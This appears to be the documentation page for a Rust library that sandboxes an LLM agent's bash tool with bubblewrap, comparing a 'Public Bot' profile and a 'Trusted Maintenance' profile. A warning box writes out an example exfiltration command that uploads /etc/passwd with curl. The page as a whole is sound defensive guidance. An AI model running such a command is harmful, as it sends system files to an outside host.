# Sandboxing

Sandboxing limits an LLM's access to host files, networks, and secrets.
Choose a profile and verify your setup before deploying.

!!! warning

    When an LLM runs shell commands, it can do anything the process can do:
    read secrets, delete files, make network requests to exfiltrate data, and
    more.

!!! warning "Shell sandboxing is not enabled by default"

    The `bash` tool runs unsandboxed unless you configure a bubblewrap profile.
    File tools (`read`, `write`, `edit`, `glob`, `grep`) are sandboxed to the
    workspace root by default. See [Enabling sandboxing].

For server-side deployments, `reloaded-code` provides two layers of
protection:

1. **Path resolvers** - restrict which files the file tools (`read`,
   `write`, `edit`, `glob`, `grep`) can access. This does NOT protect against
   shell execution.
   See [Path resolvers] for resolver types and configuration.
2. **Shell sandboxing** (Linux only) - sandbox the `bash` tool
   with kernel-level filesystem, network, and process isolation.

## Shell sandboxing

Built on [bubblewrap], a lightweight
sandboxing tool that uses Linux kernel namespaces.

- **Feature flag**: `linux-bubblewrap` (see [Feature Flags])
- **Requirement**: Linux host with `bwrap` installed

The sandbox never silently falls back to host execution. If `bwrap` is missing
or unusable, you get an explicit error.

### Enabling sandboxing

!!! warning "Shell commands can change files in the workspace"

    Even the Public Bot profile gives the shell write access to the workspace.
    File tool permissions don't restrict shell commands.
    Use an empty temporary directory for this example.

Add these dependencies to the program in [Getting Started].
Replace the existing `reloaded-code-runtime` entry.

```toml
[dependencies]
reloaded-code-runtime = { version = "0.3", features = ["linux-bubblewrap"] }
reloaded-code-bubblewrap = "0.1"
tempfile = "3"
```

Add `bash: allow` under `permission` in `agents/coder.md`.
Replace the lines from `let build_context` through `println!` with:

```rust
use reloaded_code_bubblewrap::Preset;

// Keep the temporary workspace until the run finishes.
let workspace = tempfile::tempdir()?;

// Create a sandboxed build context using the Public Bot preset.
// All agents built from this context run bash inside the sandbox.
let context = AgentBuildContext::new(
    Arc::new(runtime),
    Arc::new(load_result.catalog),
    Arc::new(CredentialResolver::new()),
    Arc::from(workspace.path()),
)
.with_temp_sandbox(Preset::PublicBot)?;

// Build a named agent - bash runs sandboxed automatically
let agent = context.build("coder")?;
let response = agent.run("Run pwd and report the working directory.").await?;
println!("{}", response.content);
```

The context keeps the sandbox's home and cache directories alive.
Your program owns the workspace.

Use `with_sandbox(profile, dirs)` for a custom profile.
Permissions still control which agents can call `bash`.
Shell isolation does not restrict file tools or `webfetch`.

To run the separate [sandbox example] on Linux, set `SYNTHETIC_API_KEY` first:

```sh
cargo run -p reloaded-code-runtime --features linux-bubblewrap --example runtime-sandboxed-bash
```

### The two profiles

!!! info "Choose between **Public Bot** and **Trusted Maintenance**."

#### Public Bot

For **untrusted or hostile input** - Discord bots, public-facing endpoints,
any scenario where you don't trust the data you're working with.

The LLM (or the user prompting it) is assumed adversarial: it will attempt
network exfiltration, credential theft, and host filesystem writes.

- Network disabled (`--unshare-net`)

- Minimal filesystem: only system runtime roots (e.g. `/usr/bin`, `/usr/lib`,
  `/lib`), workspace, and synthetic home

- Synthetic home (an empty directory mounted as `~`) replaces the real home -
  `~/.ssh` is never accessible

- Environment scrubbed: only a minimal sanitized `PATH` (standard system
  binaries) and `HOME`

- Commands run via the system `bash` or `sh` (resolved from mounted system
  paths)

See [Profile Reference] for the full mount table, environment variables,
and design rationale.

#### Trusted Maintenance

For **trusted automation** - CI/CD pipelines, build jobs, maintenance tasks
where you control the inputs.

Inputs are controlled by you, but filesystem and network escapes are still
contained to limit blast radius from accidental damage.

- Network enabled

- Full host `/` visible (read-only)

- Narrowed writable areas: workspace, synthetic home, cache root, `/tmp`

- `/etc/shadow` hidden by a memory-backed tmpfs overlay

- Selective bind-mounts of credential directories (e.g. `~/.ssh`,
  `~/.config/gcloud`) into the sandbox, with validated mount destinations

See [Profile Reference](extra-sandboxing-notes.md#trusted-maintenance) for the
full mount table, environment variables, and design rationale.

!!! danger "Trusted Maintenance is not safe for untrusted input"

    Network access remains available and the full host filesystem is readable.
    A malicious prompt could run `curl https://example.com --upload-file /etc/passwd`
    to exfiltrate data. Use this profile only for trusted inputs.

### Quick comparison

| Aspect             | Public Bot                        | Trusted Maintenance                                           |
| ------------------ | --------------------------------- | ------------------------------------------------------------- |
| Use case           | Untrusted / hostile input         | Trusted automation                                            |
| Network            | Disabled                          | Enabled                                                       |
| Host filesystem    | Minimal (bins, libs, workspace)   | Full `/` read-only                                            |
| Writable paths     | Workspace, synthetic home, `/tmp` | Workspace, synthetic home, cache, `/tmp`                      |
| `/etc` visible     | No                                | Yes (except `/etc/shadow`)                                    |
| Environment        | Cleared, minimal sanitized `PATH` | Cleared, sanitized host `PATH` + XDG Base Directory variables |
| Credential mounts  | Not supported                     | Supported (validated)                                         |
| Safe for untrusted | **Yes**                           | **No**                                                        |

### Under the hood

The sandbox sees only the host paths you mount.
The kernel enforces filesystem, network, and process isolation.

For the full mount-type reference, per-profile mount and environment tables,
and design rationale, see [Profile Reference](extra-sandboxing-notes.md).

## Security best practices

**Good practices:**

1. Use a synthetic home (e.g. `/tmp/sandbox-home-{job-id}`)
2. Mount cache root directories explicitly (the directories where build tools
   store downloaded packages and compiled artifacts)
3. Set `XDG_CACHE_HOME` and `XDG_STATE_HOME` to appropriate sandbox locations

**Anti-patterns to avoid:**

- **Real home bind** - mounting the actual home directory exposes SSH keys

- **Full credential-store mounts** - mounting `~/.ssh`, `~/.config/gcloud`
  defeats isolation

- **SSH agent forwarding** - socket forwarding bypasses filesystem restrictions

- **Broad writable host roots** - writable binds to `/opt`, `/var` increase
  blast radius

- **Unnecessary env passthrough** - inheriting secrets via environment variables

## Pre-deployment checklist

!!! tip "Before going live, consider checking the following"

**Host:**

- [ ] `bwrap` is installed and on `PATH`
- [ ] Kernel user namespaces are available

**Public Bot:**

- [ ] No outbound network connections are possible
- [ ] No host credentials are accessible
- [ ] Writes outside the workspace go to tmpfs, not the host

**Trusted Maintenance:**

- [ ] Cache and build output directories work correctly
- [ ] No unintended host paths are writable from inside the sandbox

[Preset]: https://docs.rs/reloaded-code-bubblewrap/latest/reloaded_code_bubblewrap/profile/enum.Preset.html
[Feature Flags]: feature-flags.md
[Enabling sandboxing]: #enabling-sandboxing
[Path resolvers]: tools.md#path-resolvers
[bubblewrap]: https://github.com/containers/bubblewrap
[Getting Started]: getting-started.md
[Agent file format]: agents.md
[The two profiles]: #the-two-profiles
[Profile Reference]: extra-sandboxing-notes.md#public-bot
[sandbox example]: examples.md#native-runtime
